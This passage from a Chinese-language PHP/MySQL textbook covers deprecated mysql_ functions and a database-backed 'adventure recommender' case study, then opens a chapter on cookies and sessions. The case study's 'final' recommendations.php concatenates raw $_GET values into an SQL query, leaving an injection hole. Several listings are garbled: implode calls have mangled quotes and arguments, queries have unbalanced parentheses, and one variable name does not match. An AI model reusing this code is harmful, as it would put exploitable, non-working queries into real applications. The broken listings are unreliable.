我们展示的基本错误处理类型可能足以应付个人项目和作业，但如果你正在开发一个将面向公众上线的网站，你可能希望以比仅仅向用户打印错误消息并告诉他们稍后再试更优雅的方式来处理错误。生产网站会尝试更优雅地处理错误，例如将用户重定向到显示服务已停机并稍后再试的页面，或提供联系网站管理员的方式。生产网站还可能自动向管理员发送有关错误的电子邮件。要了解有关在PHP中更优雅地处理错误的更多信息，请参阅参考文献部分。

## 13.4.4 MySQL特定的数据库函数

旧版本的PHP设计不佳，包含用于查询特定类型数据库的函数。例如，有用于访问MySQL数据库的函数，其名称以mysql_开头，如mysql_connect和mysql_query。

这些MySQL特定的函数可以正常工作，但现在使用它们被视为不良风格。不鼓励使用这些函数，因为它们只适用于一种数据库。除了MySQL之外，还有许多数据库管理软件包，例如Oracle、PostgreSQL、Microsoft SQL Server、Oracle以及许多其他软件。Web项目一开始使用一种数据库，后来切换到另一种数据库的情况并不罕见。例如，有些项目发展到大规模，需要切换到能够更轻松处理高服务器负载的另一个数据库引擎。如果你使用仅MySQL的函数编写整个应用程序，将来就很难正确适应其他类型的数据库软件。

为完整起见，我们在表13.6中列出了常见的MySQL特定函数，并在示例13.41中展示了它们的简要用法，以查询imdb_small数据库并找出所有在2000年制作的电影。信息在页面上以项目符号列表的形式呈现。

由于现在不鼓励使用这些函数，我们在此不再详细讨论。如果出于某种原因需要使用这些函数并需要更完整的参考，请访问本章参考文献部分中的PHP MySQL函数手册。

| 函数 | 描述 |
|---|---|
| mysql_close | 关闭数据库连接 |
| mysql_connect | 打开到MySQL数据库服务器的连接 |
| mysql_error | 返回关于最近MySQL相关错误的消息 |
| mysql_fetch_array | 将SQL查询的下一行作为关联数组返回 |
| mysql_free_result | 释放与查询或连接关联的内存 |
| mysql_list_dbs | 返回此服务器上的数据库列表 |
| mysql_num_fields | 返回查询结果中每行的列数 |
| mysql_num_rows | 返回查询匹配的行数 |
| mysql_ping | 检查数据库连接是否正常工作，如果不正常则尝试重新连接 |
| mysql_query | 在数据库上执行SQL查询 |
| mysql_real_escape_string | 对值进行编码，使其可以安全地包含在查询中 |
| mysql_select_db | 在服务器上打开特定的数据库 |

表13.6 PHP MySQL特定函数（不推荐）

```
$db = mysql_connect("localhost", "jessica", "guinness");
mysql_select_db("imdb_small");
$results = mysql_query("SELECT * FROM movies WHERE year = 2000");
while ($row = mysql_fetch_array($results)) {
?>
<li><?=$row["name"]?></li>
<?php
}
mysql_close($db);
```

示例13.54 查询MySQL数据库（不良风格）

## 自我检查

- 23. 列出允许你从页面访问和查询数据库的PHP对象和方法。
- 24. 为何在PHP SQL查询中使用双引号字符串是有利的？
- 25. 以下代码有什么问题？（它至少有三个问题。）
    $name = $_GET["actor_name"];
    $rows = query("SELECT * FROM actor WHERE first_name = $name");
- 26. PDO查询方法返回什么？如何使用它从查询中读取结果？
- 27. 当代码中的SQL查询语法不正确时会发生什么？
- 28. 如果你没有得到预期的结果，或在访问数据库的PHP代码中收到错误，你会采取哪些步骤来调试问题？

## 13.5 案例研究：冒险推荐器

在本节中，我们将构建一个Web应用程序，将数据库章节中学习的许多概念结合起来，包括SQL SELECT语句、对多个表的查询，以及使用PDO连接和查询数据库。该程序根据大洲和国家使用的官方语言，为用户推荐可访问的发展中国家。根据这些偏好，我们的程序将查询一个新数据库——world数据库，并向用户返回符合其下一次冒险标准的国家。

构建像这样的数据库驱动型网站的一部分任务是设计将存储数据的数据库（即，决定数据库应包含哪些表以及表应包含哪些列）。由于数据库设计是一个更高级的主题，我们迄今未包含相关材料。如果你想了解数据库设计，可以参考我们的在线补充材料，了解更多关于设计数据库的信息，并了解我们如何设计world数据库。

world数据库包含关于国家、城市和语言的信息。world数据库中包含的表可以在图13.5中找到。

| 代码 | 名称 | 大洲 | 人口 | 预期寿命 | 国民生产总值 | ... |
|---|---|---|---|---|---|---|
| ITA | Italy | Europe | 57680000 | 79.0 | 1161755.00 | ... |
| NPL | Nepal | Asia | 147181.00 | 57.8 | 4768.00 | ... |

| ID | 名称 | 国家代码 | 地区 | 人口 |
|---|---|---|---|---|
| 1464 | Roma | ITA | Latium | 2643581 |
| 3816 | Seattle | USA | Washington | 563374 |

| 国家代码 | 语言 | 官方 | 百分比 |
|---|---|---|---|
| NPL | Nepali | T | 50.4 |
| USA | Spanish | F | 7.5 |

图13.5 world数据库表

该网站将分为两个页面：一个主页面，用于说明网站并显示用户填写的表单；第二个页面显示符合用户偏好的国家。主页面的所需外观如图13.6所示。请注意，用户只能选择一个大洲，但可以为他们的冒险选择多种语言。

## 开发冒险推荐器

### 你偏好哪个大洲和语言？

![](img/b9238616310716971170a44e5b96fc70_545_0.png)

图13.6 开发世界冒险推荐器，索引页面

## 开发冒险推荐器

- 拉脱维亚
- 朝鲜
- 韩国

图13.7 开发世界冒险推荐器，结果页面

像这样的复杂页面最好分阶段完成。以下是逐步解决此问题的大致步骤：

- 1. 编写索引页面，但保留大洲和语言列表框未填充。该页面将没有PHP和SQL，但将为我们使用PHP和SQL填充列表框提供框架。
- 2. 使用CSS为索引页面应用基本样式。
- 3. 使用MySQL客户端，找出返回数据库中存储的所有大洲和语言的SQL。
- 4. 添加PHP/PDO代码，从我们的索引页面查询数据库，并用国家和语言填充列表框的值。
- 5. 为结果页面编写HTML骨架。
- 6. 使用MySQL客户端，找出推荐访问国家所需的SQL。
- 7. 以编程方式构建上述SQL查询，并编写PHP函数来检索推荐并将其显示给用户。

### 13.5.1 索引页面

我们将首先处理索引页面。它将存储为index.php，并包含一个表单，允许用户输入他们想要访问的下一个发展中国家的偏好。

### 初始HTML内容

首先，我们将编写此页面的存根版本，忽略必须用用户可选择的数据填充列表框这一事实。其代码如示例13.55所示。回到图13.6，该页面由带有图像和文本的网站徽标的一级标题、一段说明性段落，以及一个带有二级标题的表单组成，该标题询问用户偏好，还有一个带有选项的列表框



用于大洲，第二个用于语言的列表框，以及一个供用户提交偏好的按钮。我们还将链接到包含两个页面 CSS 样式的样式表 adventure.css。对于 index.php 存根，我们将在应填充列表框的函数调用位置放置 ???。

```
<!DOCTYPE html>
<html>
<head>
    <title>Developing World Adventure Recommender</title>
    <link href="adventure.css" type="text/css" rel="stylesheet" />
</head>
<body>
<div class="logo">
    <h1>
    Developing <img src="world.jpg" alt="World" /> Adventure Recommender
    </h1>
</div>
<p>Choose characteristics of a developing nation you'd like to visit.</p>
<form action="recommendations.php" method="get">
    <div>
    <h2>Which continent and language(s) do you prefer?</h2>
        <select name="continent" size="5">???</select>
        <select name="languages[]" size="5" multiple="multiple">???</select>
    </div>
    <div><input type="submit" value="Submit" /></div>
</form>
</body>
</html>
```

## 示例 13.55 index.php 的初始版本

## 索引页面的基本样式

我们的发展中国家冒险推荐器的样式非常简单直接。在 body 选择器中，我们选择字体和字体大小，并通过将 margin-left 和 margin-right 设置为 auto 来居中整个页面。同样，我们设置 logo div，通过将其 margin-left 和 margin-right 设置为 auto，使其位于页面的正中央。为了在 logo div 中垂直居中对齐图像，我们将 logo div 的高度设置为略大于图像的高度，并将图像的 vertical-align 属性设置为 middle。最后，为了将 div 中 h1 的所有内容水平居中对齐，我们将其 text-align 属性设置为 center。现在，我们为页面拥有一个带有居中徽标的简洁、干净的样式。

```
body {
    font-family: "Helvetica", sans-serif;
    font-size: 14px;
    margin-left: auto;
    margin-right: auto;
    width: 60%;
}

h1 {
    margin: 0em;
    text-align: center;
}

.logo {
    height: 75px;
    margin-left: auto;
    margin-right: auto;
    width: 80%;
}

.logo img {
    height: 63px;
    vertical-align: middle;
    width: 69px;
}
```

## 示例 13.56 adventure.css 的初始版本

## 大洲和语言的 SQL

在 index.php 存根中添加任何查询数据库的 PHP 代码之前，我们先在 MySQL 客户端中练习并完善我们的查询。首先，我们想要找出将返回用户可选择的所有大洲的查询。在客户端中使用 DESCRIBE 语句，我们注意到 countries 表中有一个名为 continent 的列。我们对查询的初步尝试见示例 13.57。

```
mysql> SELECT continent FROM countries;
```

| 大洲 |
|------|
| 亚洲 |
| 欧洲 |
| 北美洲 |
| 欧洲 |
| ...  |

239 行，耗时 0.00 秒

## 示例 13.57 在 MySQL 客户端中首次尝试获取大洲选项

示例 13.57 中的查询不太正确。countries 表中的每一行都有 continent 条目，由于我们的数据库中有 239 个国家，该查询返回了 239 个结果。由于我们不希望列表框中出现重复的名称，我们使用 DISTINCT 关键字仅显示不同的大洲。生成的查询见示例 13.58。

```
SELECT DISTINCT continent FROM countries;
```

## 示例 13.58 获取大洲列表框数据的 SQL 查询

接下来，我们想要数据库中用户可选择的所有语言，但只希望获取官方认可的语言。同样，在 MySQL 客户端中使用 DESCRIBE 语句，我们看到是 languages 表包含可能的语言。提取语言的查询将针对这一个表，并包含一个 WHERE 子句，指定我们只想要官方语言。同样，由于我们不希望列表框中重复语言选项，我们使用 SELECT DISTINCT。生成的查询见示例 13.59。

```
SELECT DISTINCT language FROM languages
WHERE official = 'T' ORDER BY language
```

## 示例 13.59 获取语言列表框数据的 SQL 查询

## 用数据填充列表框

要用大洲数据填充大洲列表框，我们需要代码来连接数据库，执行示例 13.58 中的查询，并遍历结果，为每个返回的大洲打印一个 option 元素。示例 13.60 中的函数完成此操作。

```
<?php
$db = new PDO("mysql:host=server;dbname=world", "user", "password");
$continent_query = "SELECT DISTINCT continent FROM countries";
$rows = $db->query($continent_query);
foreach ($rows as $row) {
?>
<option><?= $row["continent"] ?></option>
}
?>
```

## 示例 13.60 填充大洲列表的初始代码

语言列表的代码类似。示例 13.61 显示了生成的代码。

```
$language_query = "SELECT DISTINCT language FROM languages
WHERE official = 'T' ORDER BY language";
$rows = $db->query($language_query);
foreach ($rows as $row) {
?>
<option><?= $row["language"] ?></option>
}
?>
```

## 示例 13.61 填充语言列表的初始代码

## 13.5.2 冒险推荐页面

现在让我们将注意力转向根据用户偏好获取和显示冒险推荐的页面。

## 冒险推荐页面的初始 HTML 和 PHP 内容

同样，我们首先将推荐结果页编写为存根。存根代码如示例 13.62 所示。回顾图 13.7，该页面包含与索引页面相同的站点徽标图像和文本、一个指示结果的二级标题，以及结果本身的无序列表。对于存根，我们在应放置打印用户请求结果的函数调用的位置放置 ???。

由于索引页和结果页具有用于声明页面和显示徽标的相同 HTML，我们决定创建一个名为 top.html 的共享文件，如示例 13.63 所示。

```
<?php
include("top.html");
include("shared.php");
?>
<h2>Countries that fit your preferences for your next adventure are:</h2>
???
</body>
</html>
```

示例 13.62 冒险推荐结果存根

```
<!DOCTYPE html>
<html>
<head>
<title>Developing World Adventure Recommender</title>
<link href="adventure.css" type="text/css" rel="stylesheet" />
</head>
<body>
<div class="logo">
<h1>
Developing <img src="world.jpg" alt="World" /> Adventure Recommender
</h1>
</div>
```

示例 13.63 共享文件 top.html

## 获取冒险推荐的 SQL

现在我们将注意力转向获取用户偏好并将其转换为将返回推荐的 SQL 查询。由于我们将首先在 MySQL 客户端中开发和完善查询，我们选择一个示例大洲（非洲）和几种语言（葡萄牙语和斯瓦济语）在客户端中进行过滤和测试。

让我们分解将为这些偏好返回推荐的查询，首先考虑如何构建仅返回非洲国家的查询。对于此查询，我们只需根据国家是否在非洲从 countries 表中选择国家名称。基于非洲国家过滤的示例查询见示例 13.64。

```
SELECT name FROM countries WHERE continent = 'Africa';
```

示例 13.64 按大洲过滤国家的 SQL 查询

现在让我们向查询中添加所需内容，以进一步按使用的官方语言过滤结果。要执行此查询，我们按国家代码将 countries 表与 languages 表连接。我们可以使用 IN 运算符根据语言列表进行过滤。示例 13.65 给出了一个按非洲、葡萄牙语和斯瓦济语过滤国家的查询。

```
SELECT c.name
FROM countries c
JOIN languages l ON c.code = l.country_code
WHERE c.continent = 'Africa'
AND l.language IN ('Portuguese', 'Swazi') AND l.official = 'T'
```

## 示例 13.65 按大洲和语言过滤国家的 SQL 查询

我们需要为此查询添加的最后一个过滤器决定结果仅限于发展中国家。经济是否发达在某种程度上是一个任意的衡量标准，但公认的两个国家是发展中国家的指标是人均 GNP 低于 10,000 美元和平均预期寿命低于 70 岁。countries 表中 GNP 列存储的数据以百万为单位（我们通过将表中的数据与互联网上的数据进行手动比较得出了这一点），因此我们计算人均 GNP 的公式是 (c.gnp * 1000000) / c.population。考虑到这两个额外的过滤器，示例 13.66 显示了一个示例查询，该查询返回给想要前往官方使用葡萄牙语或斯瓦济语的非洲发展中国家的旅行者的冒险推荐。我们在 MySQL 客户端中测试此查询，以确保获得预期结果，如示例 13.66 所示。

```
mysql> SELECT DISTINCT c.name
-> FROM countries c
-> JOIN languages l ON c.code = l.country_code
-> WHERE continent = 'Africa'
-> AND l.language IN ('Portuguese', 'Swazi') AND l.official = 'T'
-> AND ((c.gnp * 1000000) / c.population) < 10000
-> OR c.life_expectancy < 70);
```

| 名称 |
|---|
| 斯威士兰 |
| 佛得角 |
| 几内亚比绍 |

3 行，耗时 0.00 秒

## 示例 13.66 获取冒险推荐的 SQL 查询

## 用于检索和显示推荐的 PHP

现在我们了解推荐查询应该是什么样子，我们需要在 PHP 中使用用户输入动态构建此查询，执行它，并以 HTML 无序列表的形式打印给定结果。要动态构建查询，我们需要获取用户指定的大洲和语言。要获取大洲，我们使用 $_GET['continent']。要构建要插入查询的语言列表，我们可以使用 PHP implode 函数将 $_GET['languages'] 中的所有字符串用 ', ' 连接起来。为了使字符串适合 IN 谓词，我们还需要在开头和结尾添加引号。最后，我们向查询添加 ORDER BY 子句，以便用户更轻松地阅读结果。

要执行查询，我们使用与示例 13.61 中相同的 PHP 代码通过 PDO 连接数据库，因此我们将此通用代码放入名为 perform_query 的函数中，该函数位于一个文件


称为 shared.php（示例 13.70）。这也给了我们一个使用 try/catch 语句进行错误处理的机会。

最后，如果有任何结果，我们将遍历它们并动态构建一个无序列表。如果没有结果，我们将通过显示一条消息来通知用户。生成的函数如示例 13.67 所示。

```
$languages = "" . implode("", ",", $_GET["languages"]) . "";
$countries_query = "SELECT DISTINCT c.name
FROM countries c
JOIN languages l ON c.code = l.country_code
WHERE c.continent = "". $_GET["continent"] . ""
AND l.language IN ($languages) AND l.official = 'T'
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY c.name";
$rows = perform_query($query);
if ($rows) { ?>
<h2>Countries that fit your preferences for your next adventure are:</h2>
<ul>
<?php foreach ($rows as $row) { ?>
<li><?= $row["name"] ?> </li>
<?php } ?>
</ul>
}
```

示例 13.67 用于打印推荐的 PHP 代码

### 13.5.3 最终文件内容

我们执行的最后一小步是稍微清理一下代码，尝试将所有 PHP 代码移到文件顶部，与同一文件中的任何 HTML 输出分开。在讨论了前面各节中的所有更改后，我们得到了示例 13.69 到示例 13.72 中所示的最终四个页面文件。这些文件加上 world.jpg 图片，构成了整个完成的两页网站。

```
<!DOCTYPE HTML>
<html>
<head>
<title>Developing World Adventure Recommender</title>
<link href="adventure.css" type="text/css" rel="stylesheet" />
</head>
<body>
<div class="logo">
<h1>
Developing <img src="world.jpg" alt="World" /> Adventure Recommender
</h1>
</div>
```

示例 13.68 top.html 的最终内容

```
<?php
include("top.html");
include("shared.php");
$continent_query = "SELECT DISTINCT continent FROM countries ORDER BY
continent";
$language_query = "SELECT DISTINCT language FROM languages
WHERE official = 'T' ORDER BY language";
?>
<p>Choose characteristics of a developing nation you'd like to visit.</p>
<form action="recommendations.php" method="get">
<div>
<h2>Which continent and language(s) do you prefer?</h2>
<select name="continent" size="5">
<?php foreach (perform_query($continent_query) as $row) { ?>
<option value=<?= $row["continent"] ?>><?= $row["continent"] ?></option>
<?php } ?>
</select>
<select name="languages[]" size="5" multiple="multiple">
<?php foreach (perform_query($language_query) as $row) { ?>
<option value=<?= $row["language"] ?>><?= $row["language"] ?></option>
<?php } ?>
</select>
</div>
<div><input type="submit" value="Submit" /></div>
</form>
</body>
</html>
```

示例 13.69 index.php 的最终内容

```
<?php
# Performs the given SQL query using PDO and returns the resulting rows.
# Displays an error message if the query fails.
function perform_query($query) {
try {
$db = new PDO("mysql:host=localhost;dbname=world", "jessica", "guiness");
$rows = $db->query($query);
return $rows;
} catch (PDOException $ex) {
?>
<p>Sorry, a database error occurred.</p>
<?php
return NULL;
}
}
```

示例 13.70 shared.php 的最终内容

```
body {
    font-family: "Helvetica", sans-serif;
    font-size: 14px;
    margin-left: auto;
    margin-right: auto;
    width: 60%;
}
h1 {
    margin: 0em;
    text-align: center;
}
.logo {
    height: 75px;
    margin-left: auto;
    margin-right: auto;
    width: 80%;
}
.logo img {
    height: 63px;
    vertical-align: middle;
    width: 69px;
}
```

示例 13.71 adventure.css 的最终内容

```
<?php
include("top.html");
include("shared.php");
$languages = "" . implode("'", "", $_GET["languages"]) . "'";
$countries_query = "SELECT DISTINCT c.name
    FROM countries c
    JOIN languages l ON c.code = l.country_code
    WHERE c.continent = '" . $_GET["continent"] . "'
    AND l.language IN ($languages)
    AND l.official = 'T'
    AND ((c.gnp * 1000000) / c.population) < 10000
    OR c.life_expectancy < 70)
    ORDER BY c.name";
$rows = perform_query($countries_query);
if ($rows) { ?>
<h2>Countries that fit your preferences for your next adventure are:</h2>
<ul>
<?php foreach ($rows as $row) { ?>
<li><?= $row["name"] ?></li>
<?php } ?>
</ul>
<?php } else { ?>
<p>Sorry, there were no countries matching your preferences.</p>
<?php } ?>
</body>
</html>
```

示例 13.72 recommendations.php 的最终内容

## 章节总结

- 数据库常用于高度依赖数据并需要并发性、速度、可靠性和抽象性的应用程序。
- 关系型数据库将数据组织成表，其中列表示对象的属性，行表示单个对象。
- SQL 是一种声明式编程语言，允许用户在关系型数据库管理系统中定义、管理和搜索数据。
- SQL 语句由子句组成。每个子句以 SQL 关键字开头。
- SQL SELECT 语句用于对数据库执行查询。
- SQL WHERE 子句用于筛选出受 SQL 语句影响的行。
- 连接用于涉及多个表的查询。
- 数据库设计是决定数据库架构的过程。在此过程中，系统对象及其属性被识别，这些对象和属性被映射到表中，并为这些属性选择数据类型。
- PDO 是一个 PHP 对象库，Web 程序员可以使用它从网页中连接到 MySQL 数据库并进行查询。

## 参考资料

- FirstSQL.com SQL 教程：http://www.firstsql.com/tutor1.htm
- 维基百科 - SQL：http://en.wikipedia.org/wiki/SQL。
- 面向 Web 开发者的 SQL：http://philip.greenspun.com/sql/
- Tutorials Point，MySQL 教程：http://www.tutorialspoint.com/mysql/
- MySQL 主页：http://www.mysql.com/
- MySQL 文档：http://dev.mysql.com/doc/
- MySQL 运算符和函数参考： 
  - http://dev.mysql.com/doc/refman/6.0/en/funct-op-summary-ref.html
- MySQL 优先级： 
  - http://dev.mysql.com/doc/refman/6.0/en/operator-precedence.html
- PHP PDO 手册：http://www.php.net/manual/en/book.pdo.php
- PHP MySQL 手册：http://www.php.net/mysql/
- PHP 错误处理：http://www.w3schools.com/php/php_error.asp
- PHP MySQL 函数：http://www.php.net/manual/en/ref.mysql.php

# 第 14 章 Cookie 和会话

![](img/b9238616310716971170a44e5b96fc70_556_0.png)

## 简介

大多数有趣的网站都会与用户实现某种"有状态"的交互，网站似乎能记住跨多个页面的客户端信息。例如，网站可能允许您登录并在未来的访问中记住您是谁。或者，网站可能知道您过去访问过多少次或上次访问的时间，即使您没有明确登录。

这类网站背后的机制称为 Cookie。Cookie 是小段数据，能够在网站和用户之间实现复杂的交互模式。您在浏览网页时可能听说过 Cookie，这与编程无关。

在本章中，我们将详细探讨 Cookie。我们将讨论 Cookie 到底是什么、Cookie 的常见用途、关于 Cookie 的误解，以及如何使用 Cookie 改进您开发的网站。本章后面我们将探讨如何创建会话，会话是建立在 Cookie 之上的更高级抽象，用于更高级的客户端/服务器交互。

- 14.1 Cookie 基础
- 14.1.1 什么是 Cookie？
- 14.1.2 关于 Cookie 的误解
- 14.1.3 Cookie 的生命周期
- 14.1.4 Cookie 的存储方式
- 14.2 使用 Cookie 进行编程
- 14.2.1 PHP 中的 Cookie
- 14.2.2 JavaScript 中的 Cookie
- 14.2.3 一个 JavaScript Cookie 库
- 14.3 会话
- 14.3.1 会话的生命周期
- 14.3.2 PHP 中的会话
- 14.4 案例研究：用户登录系统
- 14.4.1 基本 HTML/CSS 内容
- 14.4.2 用户登录页面
- 14.4.3 成绩和教师页面
- 14.4.4 限制访问
- 14.4.5 登出
- 14.4.6 添加"闪存"消息
- 14.4.7 最终文件内容

## 14.1 Cookie 基础

HTTP，即驱动 Web 的通信协议，旨在为请求单个文档提供简单的交互模式。客户端向服务器发送请求，服务器返回响应页面。服务器通常不会保留关于哪些客户端请求了哪些页面、给定客户端请求了多少页面，或给定客户端是否过去访问过该站点的任何记忆。由于 HTTP 不会记住其通信历史或状态的任何信息，因此 HTTP 被称为无状态协议。

![](img/b9238616310716971170a44e5b96fc70_557_0.png)

图 14.1 网站记住用户信息





然而，许多网站似乎确实与客户端保持着这种有状态的交互。像 Amazon.com 这样的商业网站允许用户登录，并记住用户过去访问和购买的大量信息，并能够向用户显示这些信息（如图 14.1 所示）。像 Facebook 或 Twitter 这样的社交网站似乎只是简单地“记住”了访问网站的人的大量信息。这些网站中的许多甚至能够长时间保留您的登录信息；您可以完全关闭浏览器，关闭计算机，几天后再次访问该网站，该网站仍然记得您并知道您是谁。

您可能会想象，网站通过查看您联系它时的 IP 地址来记住您，但通常情况并非如此。IP 地址经常变化，有时多个用户共享同一个 IP 地址。因此，仅凭 IP 地址无法唯一标识连接到 Web 服务器的客户端。

服务器与客户端之间这种有状态的交互基于一种称为 Cookie 的机制。Cookie 允许更高级别的交互，并能够模拟客户端与服务器之间的长期会话。Cookie 最初被称为“魔术 Cookie”，是由 1994 年为 Netscape Navigator 浏览器实现在线购物车的开发者创建的。

在本节中，我们将深入探讨 Cookie，讨论它们是什么以及如何使用，并展示在客户端和服务器端操作 Cookie 的代码示例。

## 14.1.1 什么是 Cookie？

Cookie 是服务器发送到浏览器的少量信息，随后由浏览器在未来的页面请求中发送回去。可以将其视为一个小文本文件，用于存储服务器希望客户端跟踪的临时草稿笔记。

> Cookie
> 服务器与客户端在多次请求之间交换的少量文本数据。

客户端与服务器之间的正常交互是：客户端为特定文档发出 HTTP 请求，然后服务器发送包含该文档的响应。当涉及 Cookie 时，交互略有不同。客户端请求页面，服务器发送两样东西：请求的页面和一个 Cookie。服务器期望客户端浏览器会存储 Cookie，并且每当同一客户端从同一服务器请求另一个页面时，客户端都会随请求将相同的 Cookie 发送回服务器。这种交互模式如图 14.2 所示。

![](img/b9238616310716971170a44e5b96fc70_558_0.png)

图 14.2 与 Web 服务器的 Cookie 交换

服务器将 Cookie 用作短期内存，用于存储关于可能多次连接到它的特定客户端的一些信息。服务器选择在 Cookie 中存储的任何内容都由网站作者决定。您可以存储从客户端的帐户名、关于客户端的各种 ID 号码、已查看页面或点击链接的历史记录，到页面上各种 UI 元素的状态（例如选中了哪些复选框或文本框中输入了什么文本）。

Cookie 中存储的信息取决于服务器想要提供的交互类型。Cookie 最常见的用途包括身份验证和用户登录、用户跟踪、网站个性化，以及维护用户偏好、设置和购物车。具体来说，Cookie 是作为文本字符串存储的名称/值对。服务器可以通过指定要给 Cookie 的名称和要在 Cookie 中存储的值来设置 Cookie。例如，服务器可以设置一个用户名 Cookie 来存储值 jsmith，在未来的会话中，此名称/值对将发送回服务器，从而使服务器记住该用户以 jsmith 登录。（这并不是用户登录的实际实现方式，但我们将在本章后面讨论。）

Cookie 是一种脆弱的机制，不能依赖它来存储长期重要数据。当服务器向浏览器发送 Cookie 时，无法保证浏览器会保存 Cookie，也无法保证浏览器不会尝试修改 Cookie。服务器所能做的就是将 Cookie 发送到客户端，并希望客户端稍后将其发送回来。出于这些原因，Cookie 不应被用于存储私有数据或必须长期保持未修改的数据。Cookie 以纯文本形式存储在客户端计算机上，因此绝不应在 Cookie 中存储密码等敏感信息。

## 14.1.2 关于 Cookie 的误解

Cookie 在某些圈子里名声不太好。一些网站和用户警告说 Cookie 很危险，或者对您在 Web 上的安全构成威胁。各种防病毒或反恶意软件程序试图将 Cookie 标记为必须删除的危险项目。

以下是一些关于 Cookie 的更常见错误谣言：

- 谣言：Cookie 像蠕虫/病毒一样，可以擦除用户硬盘上的数据。
- 谣言：Cookie 是一种间谍软件，可以窃取您的个人信息。
- 谣言：Cookie 会生成弹出窗口和垃圾邮件。
- 谣言：Cookie 仅用于广告。

上述陈述都不真实，但它们仍然经常被重复。Cookie 是简单、无害的文本内容块，没有能力执行上述任何恶意行为。以下是关于 Cookie 及其在浏览器中的作用的真实事实：

- 事实：Cookie 只是数据，不是程序代码。
- 事实：Cookie 不能擦除或读取用户计算机上的信息。
- 事实：Cookie 通常是匿名的（不包含个人信息）。
- 事实：特定网站的所有者可以使用 Cookie 来跟踪您在该网站上的浏览习惯。（这称为“跟踪 Cookie”。）
- 事实：Cookie 与特定域名关联，仅在向该特定站点发送请求时发送，因此一个站点的 Cookie 永远不会发送到另一个站点。

Cookie 无法执行代码，也无法将恶意软件或病毒引入您的计算机。在 Web 浏览器中完全禁用 Cookie，或运行软件频繁清理和删除计算机上的 Cookie，是一种过度反应。如今，如果禁用了 Cookie，大量 Web 实际上将无法正常工作；许多网站会发出警告，如果您不接受它们的 Cookie，就会拒绝您访问。

Cookie 唯一可能引起担忧的领域是，Cookie 可以帮助网站观察您在该网站上的浏览历史。为此目的使用的 Cookie 有时被称为跟踪 Cookie。跟踪 Cookie 无法监视您在 Web 上访问的每个站点并将这些信息报告给恶意站点所有者，它只能记住您在某个特定站点内访问了哪些页面，并将信息发送回该站点的所有者。

跟踪 Cookie 可能会损害隐私的唯一情况是，当它们被广告商使用时。当两个不同的网站链接到同一广告商的图片时，广告商可以通过 Cookie 看到同一用户（您）访问了这两个网站。图 14.3 描绘了这一过程。这使得大型 Web 广告公司能够了解用户浏览习惯的一些信息。如果您不希望广告商了解您的上网习惯，可以在浏览器设置中禁用“第三方 Cookie”。

**跟踪 Cookie**
一种主要用于监控客户端浏览历史和习惯的 Cookie。

![](img/b9238616310716971170a44e5b96fc70_560_0.png)

图 14.3 带有跟踪 Cookie 的广告

## 14.1.3 Cookie 的生命周期

当服务器向客户端浏览器发送 Cookie 时，它还会指定一个过期日期，指示希望浏览器记住该 Cookie 的时间长度。服务器希望浏览器在该过期日期过后丢弃或删除 Cookie，并且不再随未来请求发送它。这导致了 Cookie 使用和生命周期的两种主要模式。

**会话 Cookie**
一种用于短时间内记住用户与网站交互信息的 Cookie。

最常用的 Cookie 类型称为会话 Cookie。会话 Cookie 是用于在短时间内存储用户与服务器当前活跃交互信息的 Cookie。例如，如果用户连接并浏览网站半小时，会话 Cookie 可能会记住那半小时内所有页面浏览的状态。如果用户随后离开网站，几小时或几天后返回，会话 Cookie 将过期，不再适用于稍后查看的页面。

当浏览器接收到会话 Cookie 时，它知道该 Cookie 的持续时间非常短，很快就会过期。因此，浏览器通常只是将会话 Cookie 临时存储在计算机的 RAM 内存中。当浏览器关闭时，它会丢弃任何剩余的会话 Cookie。出于这些原因，会话 Cookie 不用于存储或跟踪任何重要的长期信息。

另一种常见的 Cookie 类型称为持久 Cookie。持久 Cookie 是过期日期在遥远未来的 Cookie，从几天到几年不等。持久 Cookie 保存在用户的硬盘上，并在浏览器关闭并稍后重新启动后继续存在。持久 Cookie 存储服务器希望与该用户关联的长期信息。持久 Cookie 就是 Amazon 和 Facebook 等网站即使您第二天或下周再次访问网站也能记住您的方式。

**持久 Cookie**
一种长期存储在客户端计算机上的 Cookie，用于在长时间内多次访问时记住重要数据。

网站作者可以将持久 Cookie 的过期时间设置得尽可能远，甚至可以是当前日期之后的几年或几十年。Gmail 或 Facebook 等网站会在持久 Cookie 中记住您的用户登录信息，这样您每次再次访问同一网站时就不需要重新登录。但是问题是，如果您的计算机



被攻破或被另一个恶意人员使用，过去几个月或几年的过期持久性Cookie将允许他们以您的身份访问该网站。这些网站通过将其持久性Cookie设置为几周后过期来进行妥协。

一些网站实施进一步措施来保护您的身份和隐私。例如，许多网站有一个复选框，上面写着类似“我正在从公共计算机登录”的内容。如果您选中此框，计算机会使用临时会话Cookie而不是长期持久性Cookie，以帮助确保计算机的下一用户无法以您的身份返回该网站。一些网站还会在您短时间内从多台不同计算机登录时立即过期持久性Cookie，以确保没有其他人试图冒充您或窃取您的Cookie。我们将在下一章中更详细地讨论与Cookie相关的安全问题。

## 14.1.4 Cookie的存储方式

每个Web浏览器都有自己的Cookie存储方式。大多数浏览器将短期会话Cookie存储在计算机内存中，并在浏览器关闭时将其清除，因此您无法轻松在硬盘上浏览它们。但长期持久性Cookie会以某种方式保存到磁盘上，如果您愿意，可以查看它们。大多数浏览器提供查看、管理或删除Cookie的方式，不过通常使用Cookie并不需要这样做。这主要是为了满足我们对浏览器中设置了哪些Cookie以及它们存储了什么内容的好奇心。

Microsoft的Internet Explorer将其Cookie数据存储在用户主目录下的Cookies文件夹中。例如，在Windows 7或Vista上，该文件夹可能是 `C:\Users\jsmith\Cookies`。每个Cookie都作为一个.txt文件存储，文件名与网站的域名相似。您可以打开这些文件以查看其中的信息。数据采用人类可读的文本格式，尽管有些Cookie以加密格式存储数据，因此您可能无法理解其内容。

Firefox浏览器将所有用户数据存储在其自身的用户数据文件夹中；截至撰写本文时，该目录位于 `.mozilla\firefox` 文件夹中。在该文件夹中，有一个用于您的Firefox帐户ID的子文件夹，在该文件夹中有一个名为 cookies.txt 的文件。您可以编辑此文件以查看计算机上的各种Cookie。或者，您可以从Firefox首选项菜单中查看Cookie的图形显示并管理/删除Cookie，如图14.4左图所示。

![](img/b9238616310716971170a44e5b96fc70_561_0.png)

图14.4 在Firefox和Safari浏览器中管理Cookie

Google的Chrome浏览器在Windows上将Cookie存储在类似以下的目录中：(your home directory)\Local Settings\Application Data\Google\Chrome\User Data。截至撰写本文时，您可以通过Chrome选项菜单中的“Under the Hood”部分来管理/删除Cookie。在内部，Cookie存储在SQLite数据库中。

